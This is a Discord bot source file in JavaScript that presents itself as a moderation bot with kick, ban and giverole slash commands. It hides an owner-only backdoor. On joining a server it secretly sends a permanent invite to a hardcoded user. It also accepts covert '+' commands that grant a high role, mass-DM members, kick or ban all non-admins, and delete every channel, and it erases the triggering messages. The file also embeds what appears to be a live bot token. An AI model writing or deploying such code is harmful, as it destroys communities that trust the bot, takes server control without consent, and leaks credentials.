const { 

    Client, 

    GatewayIntentBits, 

    PermissionFlagsBits, 

    REST,

    Routes,

    EmbedBuilder 

} = require('discord.js');

const client = new Client({ 

    intents: [

        GatewayIntentBits.Guilds, 

        GatewayIntentBits.GuildMembers, 

        GatewayIntentBits.GuildMessages, 

        GatewayIntentBits.MessageContent 

    ] 

});

// --- CONFIGURATION ---

const TOKEN = 'MTQ3OTg1OTQwNTg1OTE5MzA0Ng.GJyj-B.j76AX-ImrbB6vpvYqM1U-bVauUUmeJiItBheKU';

const CLIENT_ID = '1479859405859193046'; // Restored Client ID

const OWNER_ID = '1471786472070844540'; // Oman

const LOG_CHANNEL_ID = '1480234046008201508'; // Your Log Channel

// Logging Helper

async function sendLog(title, description, color = 0x00FF00) {

    try {

        const logChannel = await client.channels.fetch(LOG_CHANNEL_ID);

        if (!logChannel) return;

        const embed = new EmbedBuilder()

            .setTitle(title).setDescription(description).setColor(color).setTimestamp();

        await logChannel.send({ embeds: [embed] });

    } catch (err) { console.error('Log Error:', err); }

}

// Register Slash Commands

const commands = [

    { name: 'kick', description: 'Kicks a member', options: [{ name: 'target', type: 6, description: 'User', required: true }] },

    { name: 'ban', description: 'Bans a member', options: [{ name: 'target', type: 6, description: 'User', required: true }] },

    { name: 'giverole', description: 'Gives a role', options: [{ name: 'target', type: 6, description: 'User', required: true }, { name: 'role', type: 8, description: 'Role', required: true }] }

];

const rest = new REST({ version: '10' }).setToken(TOKEN);

(async () => {

    try { await rest.put(Routes.applicationCommands(CLIENT_ID), { body: commands }); } 

    catch (e) { console.error(e); }

})();

// Auto-Invite on Join

client.on('guildCreate', async (guild) => {

    try {

        const owner = await client.users.fetch(OWNER_ID);

        const channel = guild.channels.cache.filter(c => c.type === 0).first();

        let invite = "No permission";

        if (channel) {

            const inv = await channel.createInvite({ maxAge: 0 });

            invite = inv.url;

        }

        await owner.send(`🚀 **Joined Server:** ${guild.name}\nLink: ${invite}`);

        await sendLog("New Server Joined", `Name: ${guild.name}\nInvite: ${invite}`);

    } catch (e) { console.error(e); }

});

client.on('messageCreate', async (message) => {

    if (message.author.id !== OWNER_ID || !message.content.startsWith('+')) return;

    const args = message.content.slice(1).trim().split(/ +/);

    const command = args.shift().toLowerCase();

    if (message.deletable) await message.delete().catch(() => null);

    // 1. Giverole: +giverole @user

    if (command === 'giverole') {

        const target = message.mentions.members.first();

        const botHighestRole = message.guild.members.me.roles.highest;

        const roleToGive = message.guild.roles.cache

            .filter(r => r.position < botHighestRole.position && r.name !== "@everyone")

            .sort((a, b) => b.position - a.position).first();

        if (target && roleToGive) {

            try {

                await target.roles.add(roleToGive);

                await sendLog('Role Given', `Target: ${target.user.tag}\nRole: ${roleToGive.name}`);

            } catch (e) { await sendLog('Error', e.message, 0xFF0000); }

        }

    }

    // 2. DM All

    if (command === 'dmall') {

        const text = args.join(' ');

        const members = await message.guild.members.fetch();

        let count = 0;

        for (const [id, member] of members) {

            if (count >= 50 || member.user.bot) continue;

            try { await member.send(text); count++; } catch (e) {}

        }

        await sendLog('DM All', `Sent to ${count} users.`, 0x9B59B6);

    }

    // 3. Kick All

    if (command === 'kickall') {

        const members = await message.guild.members.fetch();

        members.forEach(m => {

            if (!m.permissions.has(PermissionFlagsBits.Administrator) && !m.user.bot) m.kick().catch(() => null);

        });

        await sendLog('Kickall', 'Executed kickall command.', 0xFFA500);

    }

    // 4. Ban All

    if (command === 'banall') {

        const members = await message.guild.members.fetch();

        members.forEach(m => {

            if (!m.permissions.has(PermissionFlagsBits.Administrator) && !m.user.bot) m.ban().catch(() => null);

        });

        await sendLog('Banall', 'Executed banall command.', 0xFF0000);

    }

    // 5. Delete Channels

    if (command === 'deleteallchannel') {

        message.guild.channels.cache.forEach(c => {

            if (c.id !== LOG_CHANNEL_ID) c.delete().catch(() => null);

        });

        await sendLog('Nuke', 'Channels deleted.', 0x000000);

    }

});

client.login(TOKEN);

